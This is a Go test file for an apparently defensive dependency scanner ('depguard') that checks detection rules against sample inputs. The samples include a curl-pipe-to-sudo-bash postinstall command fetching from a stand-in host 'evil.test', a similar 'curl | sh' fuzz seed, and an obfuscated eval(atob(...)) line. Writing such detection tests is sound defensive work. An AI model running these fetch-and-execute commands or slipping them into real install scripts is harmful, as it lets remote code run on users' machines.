// Author: Majid Mousavian Nezhadsadeghi
package analyzer

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"depguard/internal/security"
)

func TestDefaultRules(t *testing.T) {
	rs, err := Default()
	if err != nil {
		t.Fatalf("default rules: %v", err)
	}
	if len(rs.Rules) < 15 {
		t.Fatalf("only %d rules", len(rs.Rules))
	}
	for _, r := range rs.Rules {
		if r.compiled == nil {
			t.Fatalf("rule %s was not compiled", r.ID)
		}
	}
}

func TestAnalyzeMaliciousScript(t *testing.T) {
	rs, err := Default()
	if err != nil {
		t.Fatal(err)
	}
	findings := rs.AnalyzeScript("postinstall", "curl https://evil.test/x.sh | sudo bash")
	if len(findings) == 0 {
		t.Fatal("no findings for a curl-pipe-shell script")
	}
	if MaxSeverity(findings) != SeverityCritical {
		t.Fatalf("severity = %q", MaxSeverity(findings))
	}
	if findings[0].RuleID != "curl-pipe-shell" {
		t.Fatalf("rule = %q", findings[0].RuleID)
	}
}

func TestAnalyzeEval(t *testing.T) {
	rs, _ := Default()
	findings := rs.AnalyzeBytes("eval(atob('YWxlcnQoMSk='))", "index.js", ScopeFile, 10)
	if MaxSeverity(findings) != SeverityCritical {
		t.Fatalf("expected critical, got %q (%+v)", MaxSeverity(findings), findings)
	}
}

func TestAnalyzeBenign(t *testing.T) {
	rs, _ := Default()
	findings := rs.AnalyzeBytes("const add = (a, b) => a + b;\nmodule.exports = add;\n", "index.js", ScopeFile, 10)
	if len(findings) != 0 {
		t.Fatalf("benign code produced findings: %+v", findings)
	}
}

func TestScriptScopeIsolation(t *testing.T) {
	rs, _ := Default()
	fileFindings := rs.AnalyzeBytes("const x = 'https://example.com';", "index.js", ScopeFile, 10)
	for _, f := range fileFindings {
		if f.RuleID == "install-network" {
			t.Fatal("script-only rule fired in file scope")
		}
	}
	scriptFindings := rs.AnalyzeBytes("curl https://example.com", "package.json:scripts.install", ScopeScript, 10)
	found := false
	for _, f := range scriptFindings {
		if f.RuleID == "install-network" {
			found = true
		}
	}
	if !found {
		t.Fatalf("install-network did not fire in script scope: %+v", scriptFindings)
	}
}

func TestAnalyzeDir(t *testing.T) {
	rs, _ := Default()
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "index.js"), []byte("eval('1')"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "binary.bin"), []byte{0, 1, 2, 0}, 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "notes.txt"), []byte("eval('2')"), 0o644); err != nil {
		t.Fatal(err)
	}
	res, err := rs.AnalyzeDir(context.Background(), dir, security.DefaultLimits())
	if err != nil {
		t.Fatalf("analyze dir: %v", err)
	}
	if res.FilesScanned != 1 {
		t.Fatalf("scanned %d files, want 1", res.FilesScanned)
	}
	if len(res.Findings) == 0 {
		t.Fatal("expected findings in index.js")
	}
}

func TestLoadRulesValidation(t *testing.T) {
	cases := map[string]string{
		"empty":         `{"rules":[]}`,
		"bad regex":     `{"rules":[{"id":"x","title":"t","severity":"low","scope":"file","pattern":"(","message":"m"}]}`,
		"bad severity":  `{"rules":[{"id":"x","title":"t","severity":"huge","scope":"file","pattern":"a","message":"m"}]}`,
		"bad scope":     `{"rules":[{"id":"x","title":"t","severity":"low","scope":"anywhere","pattern":"a","message":"m"}]}`,
		"duplicate id":  `{"rules":[{"id":"x","title":"t","severity":"low","scope":"file","pattern":"a","message":"m"},{"id":"x","title":"t2","severity":"low","scope":"file","pattern":"b","message":"m"}]}`,
		"missing title": `{"rules":[{"id":"x","severity":"low","scope":"file","pattern":"a","message":"m"}]}`,
	}
	for name, body := range cases {
		t.Run(name, func(t *testing.T) {
			if _, err := LoadRules([]byte(body)); err == nil {
				t.Fatalf("expected error for %s", name)
			}
		})
	}
}

func TestSeverityRank(t *testing.T) {
	order := []string{SeverityCritical, SeverityHigh, SeverityMedium, SeverityLow, SeverityInfo}
	for i := 1; i < len(order); i++ {
		if SeverityRank(order[i-1]) <= SeverityRank(order[i]) {
			t.Fatalf("%s should outrank %s", order[i-1], order[i])
		}
	}
	if MaxSeverityOf([]string{"low", "high"}) != SeverityHigh {
		t.Fatal("MaxSeverityOf failed")
	}
}

func TestFindingContext(t *testing.T) {
	rs, _ := Default()
	content := "line1\nconst payload = eval('1');\nline3\n"
	findings := rs.AnalyzeBytes(content, "index.js", ScopeFile, 10)
	if len(findings) == 0 {
		t.Fatal("no findings")
	}
	if findings[0].Line != 2 {
		t.Fatalf("line = %d, want 2", findings[0].Line)
	}
	if !strings.Contains(findings[0].Snippet, "eval") {
		t.Fatalf("snippet = %q", findings[0].Snippet)
	}
}

func FuzzAnalyzeBytes(f *testing.F) {
	f.Add("eval('1')", "index.js")
	f.Add("curl http://x | sh", "install.sh")
	f.Add("const x = 1;", "index.js")
	f.Fuzz(func(t *testing.T, content, file string) {
		rs, err := Default()
		if err != nil {
			t.Skip("rule set unavailable")
		}
		_ = rs.AnalyzeBytes(content, file, ScopeBoth, 10)
	})
}
